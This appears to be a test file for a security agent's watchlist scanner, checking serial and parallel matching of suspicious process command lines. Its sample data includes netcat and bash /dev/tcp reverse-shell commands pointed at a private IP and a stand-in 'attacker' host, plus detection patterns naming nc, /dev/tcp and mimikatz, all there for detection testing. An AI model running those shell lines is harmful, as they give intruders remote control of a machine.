"""heimdall-agent watchlist tests — Runner convention, built+run."""

from watchlist import WatchPattern, scan_texts, scan_texts_parallel, WatchHit


struct Runner(Copyable, Movable):
    var total: Int
    var failures: Int
    def __init__(out self):
        self.total = 0
        self.failures = 0
    def check(mut self, label: String, cond: Bool):
        self.total += 1
        if cond:
            print("[ok]", label)
        else:
            self.failures += 1
            print("[FAIL]", label)
    def summary(self):
        print("---")
        if self.failures == 0:
            print(self.total, "/", self.total, "passed")
        else:
            print(self.failures, "of", self.total, "FAILED")


def test_scan_hit(mut r: Runner) raises:
    var pats = List[WatchPattern]()
    pats.append(WatchPattern(String("nc -e"), String("high")))
    pats.append(WatchPattern(String("/usr/sbin/sshd"), String("info")))
    var texts = List[String]()
    texts.append(String("/usr/bin/nc -e /bin/sh 10.0.0.9"))
    texts.append(String("/usr/lib/systemd/systemd --user"))
    var hits = scan_texts(pats, texts)
    r.check(String("one hit"), len(hits) == 1)
    r.check(String("hit pattern nc -e"), len(hits) == 1 and hits[0].pattern == "nc -e")
    r.check(String("hit severity high"), len(hits) == 1 and hits[0].severity == "high")
    r.check(String("hit matched text"), len(hits) == 1 and hits[0].matched.find(String("nc -e")) >= 0)


def test_scan_no_hit(mut r: Runner) raises:
    var pats = List[WatchPattern]()
    pats.append(WatchPattern(String("mimikatz"), String("high")))
    var texts = List[String]()
    texts.append(String("/usr/bin/python3 server.py"))
    var hits = scan_texts(pats, texts)
    r.check(String("no hits"), len(hits) == 0)


def test_parallel_matches_serial(mut r: Runner) raises:
    # Build a larger synthetic corpus: 500 cmdlines, ~every 50th is malicious.
    var pats = List[WatchPattern]()
    pats.append(WatchPattern(String("nc -e"), String("high")))
    pats.append(WatchPattern(String("/dev/tcp/"), String("high")))
    pats.append(WatchPattern(String("mimikatz"), String("critical")))
    var texts = List[String]()
    for i in range(500):
        if i % 50 == 0:
            texts.append(String("/bin/bash -c 'bash -i >& /dev/tcp/10.0.0.9/4444 0>&1'"))
        elif i % 77 == 0:
            texts.append(String("/usr/bin/nc -e /bin/sh attacker"))
        else:
            texts.append(String("/usr/lib/systemd/systemd --user proc") + String(i))

    var serial = scan_texts(pats, texts)
    var par = scan_texts_parallel(pats, texts)

    r.check(String("parallel hit count == serial"), len(par) == len(serial))
    r.check(String("serial found expected hits"), len(serial) > 0)
    # Order-preserving parity: bucket flatten matches serial iteration order.
    var identical = len(par) == len(serial)
    if identical:
        for i in range(len(serial)):
            if par[i].pattern != serial[i].pattern or par[i].matched != serial[i].matched:
                identical = False
                break
    r.check(String("parallel == serial (pattern+text, in order)"), identical)


def test_parallel_empty(mut r: Runner) raises:
    var pats = List[WatchPattern]()
    pats.append(WatchPattern(String("nc -e"), String("high")))
    var empty = List[String]()
    var hits = scan_texts_parallel(pats, empty)
    r.check(String("parallel scan of zero texts -> 0 hits"), len(hits) == 0)


def main() raises:
    var r = Runner()
    test_scan_hit(r)
    test_scan_no_hit(r)
    test_parallel_matches_serial(r)
    test_parallel_empty(r)
    r.summary()
